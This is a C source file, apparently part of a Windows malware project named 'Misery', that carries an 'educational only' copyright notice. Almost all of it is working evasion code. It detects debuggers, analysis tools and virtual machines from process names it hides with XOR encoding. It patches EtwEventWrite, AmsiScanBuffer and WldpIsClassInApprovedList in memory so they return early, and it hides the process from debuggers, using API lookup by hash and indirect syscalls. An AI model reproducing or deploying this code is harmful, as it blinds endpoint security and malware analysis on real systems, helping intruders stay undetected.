/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "defense.h"
#include "misery_config.h"
#include "ncrypt/resolver.h"
#include "ncrypt/syscall.h"
#include "ncrypt/strenc.h"
#include <windows.h>
#include <tlhelp32.h>
#include <ctype.h>
#include <setjmp.h>
#include <string.h>


typedef NTSTATUS (NTAPI *tNtQueryInformationProcess)(
    HANDLE, ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *tNtSetInformationProcess)(
    HANDLE, ULONG, PVOID, ULONG);
typedef NTSTATUS (NTAPI *tNtProtectVirtualMemory)(
    HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS (NTAPI *tNtClose)(HANDLE);

typedef HANDLE (WINAPI *tCreateToolhelp32Snapshot)(DWORD, DWORD);
typedef BOOL   (WINAPI *tProcess32First)(HANDLE, LPPROCESSENTRY32);
typedef BOOL   (WINAPI *tProcess32Next)(HANDLE, LPPROCESSENTRY32);
typedef PVOID  (WINAPI *tAddVeh)(ULONG, PVOID);
typedef ULONG  (WINAPI *tRemoveVeh)(PVOID);


#define DF_CURRENT_PROCESS ((HANDLE)(LONG_PTR)-1)

#define DF_PICK(hash, sysc_fn, type) \
    (SyscIsAvailable(hash) ? (type)(void *)(sysc_fn) \
                           : (type)(void *)RslrResolve(H_MOD_NTDLL, hash))

static FARPROC DfResolveK32(DWORD funcHash) {
    FARPROC p = RslrResolve(H_MOD_KERNEL32, funcHash);
    if (!p) p = RslrResolve(H_MOD_KERNELBASE, funcHash);
    return p;
}


static jmp_buf g_seh_jmp;
static bool    g_seh_armed = false;

static LONG WINAPI DefenseSehHandler(PEXCEPTION_POINTERS pExceptionInfo) {
    if (pExceptionInfo->ExceptionRecord->ExceptionCode == EXCEPTION_ACCESS_VIOLATION &&
        g_seh_armed) {
        g_seh_armed = false;
        longjmp(g_seh_jmp, 1);
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

static int g_defense_last_error = 0;


static const BYTE df_tool0[] = { 0xD7, 0x49, 0xAD, 0x3B, 0xCA, 0x54, 0xAC, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool1[] = { 0xD7, 0x49, 0xAD, 0x3B, 0xCA, 0x54, 0xAC, 0x6E, 0x93, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE df_tool2[] = { 0xD7, 0x49, 0xAD, 0x3B, 0xC2, 0x43, 0xB2, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool3[] = { 0xD7, 0x49, 0xAD, 0x3B, 0xC2, 0x43, 0xB2, 0x6E, 0x93, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE df_tool4[] = { 0xD0, 0x52, 0xB0, 0x3D, 0xD4, 0x53, 0xA3, 0x2A, 0xCC, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE df_tool5[] = { 0xDF, 0x0D, 0xF6, 0x3C, 0xC5, 0x5C, 0xEC, 0x3D, 0xDF, 0x5E };
static const BYTE df_tool6[] = { 0xDF, 0x08, 0xF0, 0x3C, 0xC5, 0x5C, 0xEC, 0x3D, 0xDF, 0x5E };
static const BYTE df_tool7[] = { 0xCE, 0x5F, 0xA3, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool8[] = { 0xCE, 0x5F, 0xA3, 0x6E, 0x93, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE df_tool9[] = { 0xC8, 0x57, 0xAE, 0x21, 0xC3, 0x59, 0xA5, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool10[] = { 0xD0, 0x52, 0xAC, 0x3C, 0xC5, 0x5C, 0xEC, 0x3D, 0xDF, 0x5E };
static const BYTE df_tool11[] = { 0xD7, 0x49, 0xAD, 0x3B, 0xC2, 0x48, 0xB1, 0x30, 0xC6, 0x58, 0xA9, 0x3D, 0xD5, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE df_tool12[] = { 0xC6, 0x4B, 0xAB, 0x35, 0xC8, 0x55, 0xAB, 0x2C, 0xC8, 0x49, 0xEC, 0x3D, 0xDF, 0x5E };
static const BYTE df_tool13[] = { 0xC6, 0x4E, 0xB6, 0x37, 0xD5, 0x4E, 0xAC, 0x2B, 0x89, 0x5E, 0xBA, 0x3D };
static const BYTE df_tool14[] = { 0xC6, 0x4E, 0xB6, 0x37, 0xD5, 0x4E, 0xAC, 0x2B, 0x91, 0x0F, 0xEC, 0x3D, 0xDF, 0x5E };
static const BYTE df_tool15[] = { 0xD1, 0x56, 0xB6, 0x37, 0xC8, 0x57, 0xB1, 0x3C, 0x89, 0x5E, 0xBA, 0x3D };
static const BYTE df_tool16[] = { 0xD1, 0x59, 0xAD, 0x20, 0xD4, 0x5E, 0xB0, 0x2E, 0xCE, 0x58, 0xA7, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool17[] = { 0xD1, 0x59, 0xAD, 0x20, 0xD3, 0x49, 0xA3, 0x21, 0x89, 0x5E, 0xBA, 0x3D };
static const BYTE df_tool18[] = { 0xD1, 0x56, 0xB5, 0x39, 0xD5, 0x5E, 0xEF, 0x2C, 0xD5, 0x5A, 0xBB, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool19[] = { 0xD6, 0x5E, 0xAF, 0x2D, 0x8A, 0x5C, 0xA3, 0x76, 0xC2, 0x43, 0xA7 };

static const BYTE df_vm0[] = { 0xD1, 0x56, 0xB5, 0x39, 0xD5, 0x5E };
static const BYTE df_vm1[] = { 0xD1, 0x59, 0xAD, 0x20 };
static const BYTE df_vm2[] = { 0xD6, 0x5E, 0xAF, 0x2D };
static const BYTE df_vm3[] = { 0xDF, 0x5E, 0xAC };
static const BYTE df_vm4[] = { 0xD1, 0x56, 0xB6, 0x37, 0xC8, 0x57, 0xB1, 0x3C };
static const BYTE df_vm5[] = { 0xD1, 0x59, 0xAD, 0x20, 0xD4, 0x5E, 0xB0, 0x2E, 0xCE, 0x58, 0xA7 };
static const BYTE df_vm6[] = { 0xD6, 0x5E, 0xAF, 0x2D, 0x8A, 0x5C, 0xA3 };


bool DefenseCheckDebugger(void) {
    tNtQueryInformationProcess pQuery = DF_PICK(
        H_FN_NTQUERYINFORMATIONPROCESS,
        SyscNtQueryInformationProcess,
        tNtQueryInformationProcess);

    if (!pQuery) {
        MiseryLog(MISERY_LOG_WARN, "DefenseCheckDebugger: NtQueryInformationProcess not resolved");
        return false;
    }

    DWORD_PTR pbi = 0;
    ULONG len = 0;
    NTSTATUS status = pQuery(DF_CURRENT_PROCESS, 0x7, &pbi, sizeof(pbi), &len);

    bool is_debugged = (status == 0 && pbi != 0);
    if (is_debugged) {
        MiseryLog(MISERY_LOG_WARN, "DefenseCheckDebugger: Debugger detected!");
        return true;
    }

    MiseryLog(MISERY_LOG_INFO, "DefenseCheckDebugger: Environment clean");
    return false;
}


bool DefenseDetectAnalysisTools(void) {
    tCreateToolhelp32Snapshot pSnap  = (tCreateToolhelp32Snapshot)(void *)DfResolveK32(H_FN_CREATETOOLHELP32SNAPSHOT);
    tProcess32First           pFirst = (tProcess32First)(void *)DfResolveK32(H_FN_PROCESS32FIRST);
    tProcess32Next            pNext  = (tProcess32Next)(void *)DfResolveK32(H_FN_PROCESS32NEXT);
    tNtClose                  pClose = DF_PICK(H_FN_NTCLOSE, SyscNtClose, tNtClose);

    if (!pSnap || !pFirst || !pNext || !pClose) {
        MiseryLog(MISERY_LOG_WARN, "DefenseDetectAnalysisTools: Failed to resolve Toolhelp functions");
        return false;
    }

    static const struct { const BYTE *enc; BYTE len; } badProcs[] = {
        { df_tool0,  sizeof(df_tool0)  },
        { df_tool1,  sizeof(df_tool1)  },
        { df_tool2,  sizeof(df_tool2)  },
        { df_tool3,  sizeof(df_tool3)  },
        { df_tool4,  sizeof(df_tool4)  },
        { df_tool5,  sizeof(df_tool5)  },
        { df_tool6,  sizeof(df_tool6)  },
        { df_tool7,  sizeof(df_tool7)  },
        { df_tool8,  sizeof(df_tool8)  },
        { df_tool9,  sizeof(df_tool9)  },
        { df_tool10, sizeof(df_tool10) },
        { df_tool11, sizeof(df_tool11) },
        { df_tool12, sizeof(df_tool12) },
        { df_tool13, sizeof(df_tool13) },
        { df_tool14, sizeof(df_tool14) },
        { df_tool15, sizeof(df_tool15) },
        { df_tool16, sizeof(df_tool16) },
        { df_tool17, sizeof(df_tool17) },
        { df_tool18, sizeof(df_tool18) },
        { df_tool19, sizeof(df_tool19) },
    };

    HANDLE hSnap = pSnap(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        g_defense_last_error = GetLastError();
        MiseryLog(MISERY_LOG_WARN, "DefenseDetectAnalysisTools: Snapshot failed (err: %d)", g_defense_last_error);
        return false;
    }

    PROCESSENTRY32 pe;
    memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(PROCESSENTRY32);

    bool found = false;
    int detection_count = 0;
    int numProcs = (int)(sizeof(badProcs) / sizeof(badProcs[0]));

    if (pFirst(hSnap, &pe)) {
        do {
            for (int i = 0; i < numProcs; i++) {
                char name[32];
                SeDec(name, badProcs[i].enc, badProcs[i].len);
                if (_stricmp(pe.szExeFile, name) == 0) {
                    MiseryLog(MISERY_LOG_WARN, "DefenseDetectAnalysisTools: Found [%s] (PID: %lu)",
                        pe.szExeFile, pe.th32ProcessID);
                    found = true;
                    detection_count++;
                    SecureZeroMemory(name, sizeof(name));
                    break;
                }
                SecureZeroMemory(name, sizeof(name));
            }
        } while (pNext(hSnap, &pe));
    }

    pClose(hSnap);

    if (found) {
        MiseryLog(MISERY_LOG_WARN, "DefenseDetectAnalysisTools: Detected %d analysis tools", detection_count);
        return true;
    }

    MiseryLog(MISERY_LOG_INFO, "DefenseDetectAnalysisTools: Environment clean");
    return false;
}


bool DefenseDetectVirtualMachine(void) {
    tCreateToolhelp32Snapshot pSnap  = (tCreateToolhelp32Snapshot)(void *)DfResolveK32(H_FN_CREATETOOLHELP32SNAPSHOT);
    tProcess32First           pFirst = (tProcess32First)(void *)DfResolveK32(H_FN_PROCESS32FIRST);
    tProcess32Next            pNext  = (tProcess32Next)(void *)DfResolveK32(H_FN_PROCESS32NEXT);
    tNtClose                  pClose = DF_PICK(H_FN_NTCLOSE, SyscNtClose, tNtClose);

    if (!pSnap || !pFirst || !pNext || !pClose)
        return false;

    static const struct { const BYTE *enc; BYTE len; } vmProcs[] = {
        { df_vm0, sizeof(df_vm0) },
        { df_vm1, sizeof(df_vm1) },
        { df_vm2, sizeof(df_vm2) },
        { df_vm3, sizeof(df_vm3) },
        { df_vm4, sizeof(df_vm4) },
        { df_vm5, sizeof(df_vm5) },
        { df_vm6, sizeof(df_vm6) },
    };

    HANDLE hSnap = pSnap(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return false;

    PROCESSENTRY32 pe;
    memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(PROCESSENTRY32);

    bool found = false;
    int numVm = (int)(sizeof(vmProcs) / sizeof(vmProcs[0]));

    if (pFirst(hSnap, &pe)) {
        do {
            char lower_name[256];
            strcpy_s(lower_name, sizeof(lower_name), pe.szExeFile);
            for (int i = 0; lower_name[i]; i++) lower_name[i] = tolower(lower_name[i]);

            for (int i = 0; i < numVm; i++) {
                char vn[16];
                SeDec(vn, vmProcs[i].enc, vmProcs[i].len);
                if (strstr(lower_name, vn) != NULL) {
                    MiseryLog(MISERY_LOG_WARN, "DefenseDetectVirtualMachine: Detected [%s]", pe.szExeFile);
                    found = true;
                    SecureZeroMemory(vn, sizeof(vn));
                    break;
                }
                SecureZeroMemory(vn, sizeof(vn));
            }
            if (found) break;
        } while (pNext(hSnap, &pe));
    }

    pClose(hSnap);
    return found;
}


bool DefensePatchETW(void) {
    FARPROC pEtw = RslrResolve(H_MOD_NTDLL, H_FN_ETWEVENTWRITE);
    if (!pEtw) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchETW: EtwEventWrite not resolved");
        return false;
    }

    tNtProtectVirtualMemory pProtect = DF_PICK(
        H_FN_NTPROTECTVIRTUALMEMORY, SyscNtProtectVirtualMemory, tNtProtectVirtualMemory);
    tAddVeh    pAddVeh    = (tAddVeh)(void *)DfResolveK32(H_FN_ADDVECTOREDEXCEPTIONHANDLER);
    tRemoveVeh pRemoveVeh = (tRemoveVeh)(void *)DfResolveK32(H_FN_REMOVEVECTOREDEXCEPTIONHANDLER);

    if (!pProtect || !pAddVeh || !pRemoveVeh) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchETW: Failed to resolve protection functions");
        return false;
    }

    PVOID  protBase = (PVOID)pEtw;
    SIZE_T protSize = 1;
    ULONG  oldProt  = 0;
    NTSTATUS st = pProtect(DF_CURRENT_PROCESS, &protBase, &protSize,
                           PAGE_EXECUTE_READWRITE, &oldProt);
    if (st != 0) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchETW: NtProtectVirtualMemory failed (0x%08lX)", st);
        return false;
    }

    BYTE ret = 0xC3;

    PVOID vehHandle = pAddVeh(1, (PVOID)DefenseSehHandler);
    if (!vehHandle) {
        pProtect(DF_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);
        MiseryLog(MISERY_LOG_WARN, "DefensePatchETW: AddVectoredExceptionHandler failed");
        return false;
    }

    if (setjmp(g_seh_jmp) == 0) {
        g_seh_armed = true;
        memcpy((void *)pEtw, &ret, 1);
        g_seh_armed = false;

        pRemoveVeh(vehHandle);
        pProtect(DF_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);
        MiseryLog(MISERY_LOG_INFO, "DefensePatchETW: Success");
        return true;
    } else {
        g_seh_armed = false;
        pRemoveVeh(vehHandle);
        pProtect(DF_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);
        MiseryLog(MISERY_LOG_WARN, "DefensePatchETW: Exception during memcpy");
        return false;
    }
}


bool DefensePatchAMSI(void) {
    WCHAR amsiDll[9];
    amsiDll[0] = L'a'; amsiDll[1] = L'm'; amsiDll[2] = L's'; amsiDll[3] = L'i';
    amsiDll[4] = L'.'; amsiDll[5] = L'd'; amsiDll[6] = L'l'; amsiDll[7] = L'l';
    amsiDll[8] = 0;

    HMODULE hAmsi = RslrLoadModule(amsiDll);
    SecureZeroMemory(amsiDll, sizeof(amsiDll));
    if (!hAmsi) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchAMSI: amsi.dll not found");
        return false;
    }

    FARPROC pAmsiScanBuffer = RslrResolve(H_MOD_AMSI, H_FN_AMSISCANBUFFER);
    if (!pAmsiScanBuffer) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchAMSI: AmsiScanBuffer not resolved");
        return false;
    }

    tNtProtectVirtualMemory pProtect = DF_PICK(
        H_FN_NTPROTECTVIRTUALMEMORY, SyscNtProtectVirtualMemory, tNtProtectVirtualMemory);
    tAddVeh    pAddVeh    = (tAddVeh)(void *)DfResolveK32(H_FN_ADDVECTOREDEXCEPTIONHANDLER);
    tRemoveVeh pRemoveVeh = (tRemoveVeh)(void *)DfResolveK32(H_FN_REMOVEVECTOREDEXCEPTIONHANDLER);

    if (!pProtect || !pAddVeh || !pRemoveVeh) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchAMSI: Failed to resolve protection functions");
        return false;
    }

    PVOID  protBase = (PVOID)pAmsiScanBuffer;
    SIZE_T protSize = 3;
    ULONG  oldProt  = 0;
    NTSTATUS st = pProtect(DF_CURRENT_PROCESS, &protBase, &protSize,
                           PAGE_EXECUTE_READWRITE, &oldProt);
    if (st != 0) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchAMSI: NtProtectVirtualMemory failed (0x%08lX)", st);
        return false;
    }

    BYTE patch[] = { 0x31, 0xC0, 0xC3 };

    PVOID vehHandle = pAddVeh(1, (PVOID)DefenseSehHandler);
    if (!vehHandle) {
        pProtect(DF_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);
        MiseryLog(MISERY_LOG_WARN, "DefensePatchAMSI: AddVectoredExceptionHandler failed");
        return false;
    }

    if (setjmp(g_seh_jmp) == 0) {
        g_seh_armed = true;
        memcpy((void *)pAmsiScanBuffer, patch, 3);
        g_seh_armed = false;

        pRemoveVeh(vehHandle);
        pProtect(DF_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);
        MiseryLog(MISERY_LOG_INFO, "DefensePatchAMSI: Success");
        return true;
    } else {
        g_seh_armed = false;
        pRemoveVeh(vehHandle);
        pProtect(DF_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);
        MiseryLog(MISERY_LOG_WARN, "DefensePatchAMSI: Exception during memcpy");
        return false;
    }
}


bool DefensePatchWLDP(void) {
    FARPROC pWldpFunc = RslrResolve(H_MOD_WLDP, H_FN_WLDPISCLASSINAPPROVEDLIST);
    if (!pWldpFunc) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchWLDP: wldp.dll not loaded or function not found");
        return false;
    }

    tNtProtectVirtualMemory pProtect = DF_PICK(
        H_FN_NTPROTECTVIRTUALMEMORY, SyscNtProtectVirtualMemory, tNtProtectVirtualMemory);
    tAddVeh    pAddVeh    = (tAddVeh)(void *)DfResolveK32(H_FN_ADDVECTOREDEXCEPTIONHANDLER);
    tRemoveVeh pRemoveVeh = (tRemoveVeh)(void *)DfResolveK32(H_FN_REMOVEVECTOREDEXCEPTIONHANDLER);

    if (!pProtect || !pAddVeh || !pRemoveVeh) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchWLDP: Failed to resolve protection functions");
        return false;
    }

    PVOID  protBase = (PVOID)pWldpFunc;
    SIZE_T protSize = 3;
    ULONG  oldProt  = 0;
    NTSTATUS st = pProtect(DF_CURRENT_PROCESS, &protBase, &protSize,
                           PAGE_EXECUTE_READWRITE, &oldProt);
    if (st != 0) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchWLDP: NtProtectVirtualMemory failed (0x%08lX)", st);
        return false;
    }

    BYTE patch[] = { 0x31, 0xC0, 0xC3 };

    PVOID vehHandle = pAddVeh(1, (PVOID)DefenseSehHandler);
    if (!vehHandle) {
        pProtect(DF_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);
        MiseryLog(MISERY_LOG_WARN, "DefensePatchWLDP: AddVectoredExceptionHandler failed");
        return false;
    }

    if (setjmp(g_seh_jmp) == 0) {
        g_seh_armed = true;
        memcpy((void *)pWldpFunc, patch, 3);
        g_seh_armed = false;

        pRemoveVeh(vehHandle);
        pProtect(DF_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);
        MiseryLog(MISERY_LOG_INFO, "DefensePatchWLDP: Success");
        return true;
    } else {
        g_seh_armed = false;
        pRemoveVeh(vehHandle);
        pProtect(DF_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);
        MiseryLog(MISERY_LOG_WARN, "DefensePatchWLDP: Exception during memcpy");
        return false;
    }
}


bool DefenseHideFromDebugger(void) {
    tNtSetInformationProcess pNtSetInfo = DF_PICK(
        H_FN_NTSETINFORMATIONPROCESS,
        SyscNtSetInformationProcess,
        tNtSetInformationProcess);

    if (!pNtSetInfo) {
        MiseryLog(MISERY_LOG_WARN, "DefenseHideFromDebugger: NtSetInformationProcess not resolved");
        return false;
    }

    DWORD hide = 1;
    NTSTATUS status = pNtSetInfo(DF_CURRENT_PROCESS, 0x11, &hide, sizeof(hide));

    if (status != 0) {
        MiseryLog(MISERY_LOG_WARN, "DefenseHideFromDebugger: NtSetInformationProcess failed (0x%08lX)", status);
        return false;
    }

    MiseryLog(MISERY_LOG_INFO, "DefenseHideFromDebugger: Success");
    return true;
}


bool DefenseHideProcessFromToolhelp(void) {
    MiseryLog(MISERY_LOG_INFO, "DefenseHideProcessFromToolhelp: Requires kernel support (skipping)");
    return false;
}


void DefenseResetSecurityChecks(void) {
    g_defense_last_error = 0;
}

int DefenseGetLastError(void) {
    return g_defense_last_error;
}
